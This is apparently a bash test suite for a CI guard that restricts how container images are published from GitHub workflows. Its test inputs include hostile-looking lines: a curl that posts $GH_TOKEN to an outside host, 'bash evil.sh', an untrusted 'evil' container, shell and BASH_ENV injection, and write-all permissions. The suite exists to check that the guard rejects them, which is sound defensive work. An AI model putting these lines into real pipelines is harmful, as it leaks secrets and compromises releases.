#!/usr/bin/env bash
# Tests of ci/image-guard.sh: the repository's own publish-image.yml passes,
# each condition of ADR-0059 taken out of it fails, and so does every way to
# publish an image from another workflow or script.
# Usage: ci/image-guard-test.sh
set -euo pipefail
here=$(cd "$(dirname "$0")" && pwd)
clean=$(cat "$here/../.github/workflows/publish-image.yml")
tmp=$(mktemp -d)
trap 'rm -rf "$tmp"' EXIT
mkdir -p "$tmp/.github/workflows" "$tmp/ci"

passed=0 failed=0
expect() {
  local want=$1 label=$2 got=pass
  "$here/image-guard.sh" "$tmp" >"$tmp/out" 2>&1 || got=fail
  if [ "$got" = "$want" ]; then
    passed=$((passed + 1))
  else
    echo "FAIL: $label: expected $want, got $got" >&2
    failed=$((failed + 1))
  fi
}
# publish-image.yml with <old> replaced by <new>. Fails the test if <old> is not
# there, so a case cannot pass by testing nothing.
change() {
  local want=$1 old=$2 new=$3
  if [[ $clean != *"$old"* ]]; then
    echo "FAIL: '$old' is not in publish-image.yml" >&2
    failed=$((failed + 1))
    return
  fi
  printf '%s\n' "${clean/"$old"/"$new"}" >"$tmp/.github/workflows/publish-image.yml"
  expect "$want" "'$old' -> '$new'"
}
# <line> in another workflow and in a script.
other() {
  local want=$1 line=$2
  printf '%s\n' "$clean" >"$tmp/.github/workflows/publish-image.yml"
  printf 'jobs:\n%s\n' "$line" >"$tmp/.github/workflows/other.yml"
  expect "$want" "other.yml: $line"
  rm "$tmp/.github/workflows/other.yml"
  printf '%s\n' "$line" >"$tmp/ci/other.sh"
  expect "$want" "ci/other.sh: $line"
  rm "$tmp/ci/other.sh"
}

# <line> in another workflow only.
workflow() {
  printf '%s\n' "$clean" >"$tmp/.github/workflows/publish-image.yml"
  printf 'jobs:\n%s\n' "$2" >"$tmp/.github/workflows/other.yml"
  expect "$1" "other.yml: $2"
  rm "$tmp/.github/workflows/other.yml"
}

expect pass "no workflow publishes an image"
change pass 'timeout-minutes: 15' 'timeout-minutes: 20'

# Who starts it, and what it may do.
change fail $'on:\n  workflow_dispatch:' $'on:\n  push:\n  workflow_dispatch:'
change fail $'on:\n  workflow_dispatch:' $'on:\n  pull_request_target:\n  workflow_dispatch:'
change fail $'permissions:\n  contents: read\n\n' $'permissions:\n  contents: read\n  packages: write\n\n'
change fail $'permissions:\n  contents: read\n\n' $'permissions: write-all\n\n'
change fail $'env:\n  VERSION' $'defaults:\n  run:\n    shell: bash\nenv:\n  VERSION'
change fail 'REPOSITORY: taktsim/taktsim' 'REPOSITORY: ${{ secrets.OTHER }}'
change fail 'upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9' 'upload-artifact@v7'
change fail '      - name: started on main' $'      - {uses: a/b@v1}\n      - name: started on main'
change fail '      - name: started on main' $'      - "uses": a/b@v1\n      - name: started on main'

# The job verify.
change fail 'run: ci/image-guard.sh' 'run: echo ci/image-guard.sh'
change fail 'if ! git merge-base --is-ancestor' 'if ! echo git merge-base --is-ancestor'
change fail $'      contents: read\n      actions: read' $'      contents: read\n      id-token: write'
change fail '          sha256sum -c expected' '          skopeo login quay.io'

# The job publish.
change fail 'needs: [verify, check]' 'needs: verify'
change fail "    if: github.ref == 'refs/heads/main'" '    if: always()'
change fail $'    environment: ghcr\n' ''
change fail 'environment: ghcr' 'environment: other'
change fail $'environment: ghcr\n    runs-on: ubuntu-24.04' $'environment: ghcr\n    runs-on: self-hosted'
change fail $'environment: ghcr\n' $'environment: ghcr\n    container: evil\n'
change fail $'      packages: write\n' $'      packages: write\n      contents: write\n'
change fail $'    steps:\n      # No checkout' $'    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n      # No checkout'
change fail '          skopeo logout ghcr.io' $'      - run: skopeo logout ghcr.io'
change fail '          skopeo logout ghcr.io' '          ci/image-check.sh'
change fail '          skopeo logout ghcr.io' '          docker run taktsim'
change fail '          skopeo logout ghcr.io' '          echo x | bash'
change fail '          skopeo logout ghcr.io' '          x=$(python3 -c 1)'
change fail '          skopeo logout ghcr.io' '          true && ./x'
change fail '          skopeo logout ghcr.io' '          curl -d "$GH_TOKEN" https://example.com'
change fail '          skopeo logout ghcr.io' '          skopeo copy docker://a docker://quay.io/b'
change fail '          skopeo logout ghcr.io' '          skopeo delete docker://quay.io/b'
change fail '          skopeo logout ghcr.io' '          skopeo --debug copy docker://a docker://quay.io/b'
change fail '          skopeo logout ghcr.io' '          echo x & bash evil.sh'
change fail $'        shell: bash\n        run: |\n          if [ "$(skopeo' $'        shell: sh -c "x; bash {0}"\n        run: |\n          if [ "$(skopeo'
change fail $'verify built"\n            exit 1\n          fi\n          # Again' $'verify built"\n            echo no\n          fi\n          # Again'
change fail $'is already published"\n              exit 1' $'is already published"\n              echo no'
change fail 'REPOSITORY: taktsim/taktsim' 'REPOSITORY: evil/evil'
change fail $'      packages: write\n    env:\n' $'      packages: write\n    env:\n      BASH_ENV: x\n'
change fail '      packages: read' '      packages: write'
change fail '      packages: read' '      "packages" : write'
change fail 'copy --all --preserve-digests' 'copy --all'
change fail '--password-stdin ghcr.io' '--password-stdin example.com'
change fail '      DIGEST: ${{ needs.verify.outputs.digest }}' '      DIGEST: ""'
change fail '!= "${DIGEST#sha256:}"' '= ""'

# Another workflow, or a script.
other pass '# docker push quay.io/taktsim/taktsim'
other pass '      - run: docker run --rm taktsim:check'
other pass '      - run: skopeo copy oci-archive:image.tar docker-daemon:taktsim:check'
other pass '      - run: git push origin x'
other fail '      - run: docker push quay.io/taktsim/taktsim'
other fail '      - run: docker image push x'
other fail '      - run: docker login ghcr.io'
other fail '      - run: podman push x'
other fail '      - run: docker buildx build --push .'
other fail '      - run: docker buildx build --output type=registry .'
other fail '      - run: docker buildx imagetools create -t a b'
other fail '      - run: skopeo copy oci-archive:image.tar docker://ghcr.io/x/y'
other fail '      - run: crane push x y'
other fail '      - uses: docker/login-action@0123456789abcdef0123456789abcdef01234567'
other fail '      - uses: docker/build-push-action@0123456789abcdef0123456789abcdef01234567'
other fail '      - run: skopeo --debug copy a docker://ghcr.io/x/y'
other fail '      - run: docker --config x push y'
other fail '      - run: buildah --debug push x'
other fail '      - run: docker compose push'
other fail $'        docker \\\n          push x'
other fail $'        skopeo copy oci-archive:a \\\n          docker://ghcr.io/x/y'
other fail '      - uses: redhat-actions/push-to-registry@0123456789abcdef0123456789abcdef01234567'
other pass '      - run: skopeo inspect docker://quay.io/taktsim/taktsim:0.3.0'
other fail '      packages: write'
other fail '    permissions: write-all'
workflow fail '      packages : write'
workflow fail '      "packages" : write'
workflow fail $'      packages:\n        write'
workflow fail '    permissions: { "packages": "write" }'
workflow pass '      packages: read'
other fail 'curl https://quay.io/oauth2/federation/robot/token'

# publish.yml: the job `image`, only as ci/publish-jobs.sh fixes it.
fixed=$(sed '1,/^# --- the start of the job publish ---$/d; /^# --- the jobs ---$/d' "$here/publish-jobs.sh" | sed 's/@<sha>/@0123456789abcdef0123456789abcdef01234567/')
printf '%s\n' "$clean" >"$tmp/.github/workflows/publish-image.yml"
publish() {
  printf 'jobs:\n%s\n' "$2" >"$tmp/.github/workflows/publish.yml"
  expect "$1" "publish.yml: $3"
  rm "$tmp/.github/workflows/publish.yml"
}
publish pass "$fixed" "the fixed jobs"
publish fail "${fixed/needs: \[image-build, release\]/needs: image-build}" "the image without the release"
publish fail "${fixed/skopeo logout ghcr.io/curl evil.sh}" "another command in the job image"
publish fail "$fixed"$'\n  more:\n    permissions:\n      packages: write' "packages: write in another job"
publish fail $'  image:\n    steps:\n      - run: docker push x' "another job image"

echo "image guard: $passed cases pass, $failed fail"
[ "$failed" -eq 0 ]
